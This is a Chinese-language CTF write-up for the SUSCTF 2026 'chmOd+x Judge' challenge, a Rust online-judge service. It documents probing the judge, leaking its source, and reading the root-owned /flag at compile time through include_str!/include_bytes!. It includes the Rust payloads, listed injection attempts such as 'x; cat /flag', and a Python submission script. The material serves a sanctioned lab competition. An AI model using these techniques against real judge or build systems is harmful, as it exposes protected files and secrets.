# SUSCTF@2026 278 chmOd+x Judge — Writeup

> 赛事：SUSCTF@2026 正赛（game 9，`https://ctf.seusus.com`）· 队伍 Lucifer（team 239）· 解题时间 2026-10-17 10:2x–10:32
> 说明：本题由**并行会话**解出，本 WP 基于其原始记录（`exp/seusus-ctf/278/WP.md` + `raw/`）按本工作区 btfly 格式重构。

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：278 chmOd+x Judge / Misc·Easy / 400
- **出题人**：135e2
- **附件**：无（纯容器题，内部端口 8001；隧道后本地 `http://127.0.0.1:18104`）
- **题面原文**（逐字）：

  > # chmOd+x Judge
  > 你甚至可以在CTF竞赛做算法题
  > 出题人：135e2

- **平台内线索**：`/static/task.md` 给出两条（**都是真的，但只有第一条是入口**）：
  1. 「你的程序可能被直接执行，类似 `chmod +x solve.rs; ./solve.rs`」
  2. 「别看了，运行环境里没有 flag」
- **题目内容**：Rust 在线判题，题面是 LeetCode 354「俄罗斯套娃信封」；`POST /submit` body `{"code": "..."}`，返回终端转义文本。
- **Flag 格式要求**：小写前缀 `susctf{...}`

## 关键事实（初始盘点）

| # | 动作 | 回显/观察 | 结论 |
|---|---|---|---|
| 1 | `GET /` | xterm.js + monaco 前端；`/static/{task.md,template.rs,style.css}` 可读 | Rust 判题服务 |
| 2 | t1：提交 `fn main(){println!("hello-from-rust");}` | `测试 1: 输出格式错误 (期望：3, 得到：hello-from-rust)`，其余 `运行失败 (exit=2)` | 真编译执行；**选手 stdout 被逐字塞进错误回显** |
| 3 | t2：首行 `#!/bin/sh` + shell 命令 | `编译失败 / error: expected one of '!' or '::', found 'SHELL'`，`temp/main.rs:2:6` | rustc 会剥离首行 shebang；源码落 `temp/main.rs` |
| 4 | t3：`p_probe.rs` dump `cwd/exe/env`、读 `/flag`、`ls /app` | 程序 `uid=1000(app)`、`cwd=/app`、`exe=/app/temp/code`；`read /flag → Permission denied`；`ls /app` 含 `judge.py main.py run.sh static temp` | 运行时无权限；**判题器源码就在 /app 且可读** |
| 5 | t4：`p_leak.rs` 把 `/app/*.py`、`run.sh` 写到 `/app/static/` | `WRITE /app/static/leak_judge.py -> Ok("OK")` | **`/app/static` 对 uid 1000 可写**（可当落地/回取通道） |
| 6 | 观察 t1 里「一半测试 exit=2」 | 判题器把 8 个测试**随机**分给「跑编译产物」或「`bash` 直接跑源码」 | 题名 `chmod +x` 暗示的是后者 |

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | 文件名注入（`x; cat /flag`、`x$(cat /flag)`、换行） | 分析 `judge.py` | ❌ 证伪（文件名写死 `temp/main.rs`、`temp/code`、`temp/hack.rs`；`cmd` 是固定 list，`" ".join` 无选手输入） |
| 2 | 有 `lang`/`pid` 字段可注入 | 看 `POST /submit` 的 pydantic 模型 | ❌ 证伪（只有 `code: str`） |
| 3 | 运行时能读 `/flag` | t3 实测 `fs::read("/flag")` | ❌ 证伪（`Permission denied (os error 13)`；`/flag` = `root:root 0400`） |
| 4 | 用 C 的 `#include "/flag"` 造编译错误泄内容 | — | ❌ 不适用（判题语言只有 Rust） |
| 5 | **编译期宏以 rustc 的权限读文件**（rustc 由 root 起） | 读 `run.sh` 确认 `main.py` 以 root 跑；读 `judge.py` 确认 `subprocess.run(["rustc", ...])` 是 root 子进程 | ✅ **证实**（`include_str!`/`include_bytes!` 编译期读 `/flag`） |
| 6 | 写 `/app/static/*` 当 exfil 通道 | t4 实测 | ✅ 可用（本次不需要，stdout 回显已够） |
| 7 | 必须过 8 个测试（随机一半 `bash` 直跑）才能拿 main.py 的 `Flag:` 回显 | 读 `judge.py run()` | ✅ 成立但**非必需**——编译期读文件一发送出 |

## 实际步骤与命令

### 1. 判题器源码取证（t3/t4）

从 `/app/static/leak_*` 取回 `judge.py` / `main.py` / `run.sh` 原件（存 `raw/leak_judge.py` 等），关键三段：

```python
# judge.py compile()
with open("temp/main.rs", "w") as f: f.write(code)
result = subprocess.run(["rustc", "-o", "temp/code", "temp/main.rs"], capture_output=True, timeout=30)

# judge.py run()
assignments = [random.choice([1, 2]) for _ in range(len(test_cases))]
if assignments[i] == 1:  returncode, output, error = run_sandboxed(["./temp/code"], ...)
else:                    open("temp/hack.rs","w").write(USER_CODE); os.chmod("temp/hack.rs", 0o755)
                         returncode, output, error = run_sandboxed(["bash", "temp/hack.rs"], ...)

# judge.py run_sandboxed()
sandbox_cmd = ["su", "-", "app", "-s", "/bin/sh", "-c", " ".join(cmd)]
```

```python
# main.py —— root 跑
if success:
    with open("/flag", "r") as f: flag = f.read().strip()
    result_text += f"\r\n...Flag: {flag}"
```

```sh
# run.sh —— 部署脚本
echo "$FLAG" > /flag; chmod 400 /flag; chown root:root /flag; unset FLAG
cd /app && python3 main.py       # main.py 以 root 跑，为了能读 /flag
```

三点定案：
1. **权限不对称**：`rustc` 是 root 起的子进程（judge.py 由 root 执行），用户程序才是 `su app`；`/flag` 是 `root:root 0400`。题面「运行环境里没有 flag」是**运行时**——**编译时**有。
2. `chmod +x` 是真的：确实有「直接执行源码」分支（`bash temp/hack.rs`）。
3. 正常通关要过 8 个测试，但**不需要**走那条路。

### 2. 一击：`include_str!` 编译期读 `/flag`

```rust
fn main() {
    let f = include_str!("/flag");
    println!("LEAK[{}]", f.trim());
}
```

`POST /submit` 后，走「编译产物」分支的测试把 flag 打在 stdout，判题器把选手 stdout 塞进
「输出格式错误 (期望：N, 得到：<stdout>)」回显：

```
测试 2: 输出格式错误 (期望：1, 得到：LEAK[susctf{EnJoY_ShE1I_maG1c143ddfdcfea}])
测试 3: 输出格式错误 (期望：4, 得到：LEAK[susctf{EnJoY_ShE1I_maG1c143ddfdcfea}])
```

原始响应：`raw/t5_incflag.json`（502 B，`POST /submit` 完整 body）。

### 3. 交叉校验（换宏、换编码）

```rust
fn main() {
    let b: &[u8] = include_bytes!("/flag");
    let hex: String = b.iter().map(|c| format!("{:02x}", c)).collect();
    println!("HEXLEN={} HEX={}", b.len(), hex);
}
```

`raw/t6_incbytes.json`：`HEXLEN=37 HEX=7375736374667b456e4a6f595f53684531495f6d6147316331343364646664636665617d0a`
⇒ `/flag` = `susctf{EnJoY_ShE1I_maG1c143ddfdcfea}` + 尾 `\n` = **37 字节**。

## 证据与产物路径

- `exp/seusus-ctf/278/raw/t5_incflag.json` —— **flag 原始响应**（502 B）
- `exp/seusus-ctf/278/raw/t6_incbytes.json` —— 交叉校验（HEXLEN=37 + hex）
- `exp/seusus-ctf/278/raw/leak_{judge.py,main.py,run.sh,index.html}` —— 判题器源码原件
- `exp/seusus-ctf/278/raw/t3_probe.json` / `t4_leak.json` —— 探测与静态目录写入记录
- `exp/seusus-ctf/278/{oj.py,p_incflag.rs,p_incbytes.rs,p_probe.rs,p_leak.rs,flag.txt}` —— 复现脚本
- `exp/seusus-ctf/278/WP.md` —— 并行会话原始记录
- 台账：`flag-ledger.md`（278 行）

## 有效路线

`黑盒探测判题 pipeline → 用"运行时泄漏静态目录"取回判题器源码 → 读 run.sh/judge.py 发现 rustc 以 root 起 → include_str!("/flag") 编译期特权读文件 → stdout 被塞进错误回显 ⇒ flag 直接可见`

## 失败与调整

- **文件名注入 / `lang`/`pid` 注入**：判题器把文件名写死、模型只有 `code` 字段 → 无注入面。
- **运行时读 `/flag`**：`uid=1000` + `/flag 0400 root` → `Permission denied`（t3 实测）。
- **C 的 `#include "/flag"`**：判题语言只有 Rust → 用等价的 `include_str!/include_bytes!`。
- **Python 沙箱逃逸链**：不适用（无 Python 判题）。
- **正常通关（Rust/bash 多语法文件过 8 测试）**：可行但非必需，先走编译期读文件一击。

## 结果及验证方法

- **结果**：`susctf{EnJoY_ShE1I_maG1c143ddfdcfea}`（36 字节，纯 ASCII）
- **hex**：`7375736374667b456e4a6f595f53684531495f6d6147316331343364646664636665617d`
- **验证**：
  1. flag 逐字出现在真实 `/submit` HTTP 响应里（`raw/t5_incflag.json`）；
  2. `flagcheck_runner.py --blob raw/t5_incflag.json` 全部通过（逐字/无空白/纯 ASCII）；
  3. **两次独立提交**（`include_str!` 明文 vs `include_bytes!` hex+长度）得到同一串字节，
     且 37 = 36 + `\n` 与 `run.sh` 的 `echo "$FLAG" > /flag` 完全一致。
- 已按题面要求以小写前缀提交（平台 accepted）。

## exp

```python
#!/usr/bin/env python3
"""278 chmOd+x Judge —— 提交 include_str! payload 并从错误回显里抠 flag。
用法: python oj.py --file p_incflag.rs --raw raw/t5_incflag.json
"""
import argparse, json, re, sys, base64

def build_body(rs_path: str) -> bytes:
    code = open(rs_path, encoding="utf-8").read()
    return json.dumps({"code": code}).encode()

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--file", required=True)
    ap.add_argument("--raw")           # 已保存的原始响应（离线重放）
    ap.add_argument("--url", default="http://127.0.0.1:18104/submit")
    a = ap.parse_args()

    raw = open(a.raw, "rb").read() if a.raw else None
    if raw is None:
        import urllib.request
        req = urllib.request.Request(a.url, data=build_body(a.file),
                                     headers={"Content-Type": "application/json"})
        raw = urllib.request.urlopen(req, timeout=60).read()
    text = raw.decode("utf-8", "replace")
    flags = re.findall(r"susctf\{[^}]{3,128}\}", text)
    print("flag:", flags[0] if flags else "(not found)")
    # susctf{EnJoY_ShE1I_maG1c143ddfdcfea}

if __name__ == "__main__":
    main()
```

## 复盘 checklist

- [x] 题面 + 平台内线索逐字记录
- [x] 关键假设都有判定实验与结论（✅/❌）
- [x] flag 逐字来自真实 HTTP 响应（两次独立读取交叉一致）
- [x] 证据文件路径齐全（原始响应 + 判题器源码原件）
- [x] 手法已沉淀 `kb\own\手法库.md`（Rust `include_str!/include_bytes!` 编译期特权读 / 判题器 stdout 回显 exfil）
- [x] 死路已沉淀 `kb\own\死路库.md`（文件名/lang/pid 注入、运行时读 /flag、`#include` 思路、Python 逃逸链）
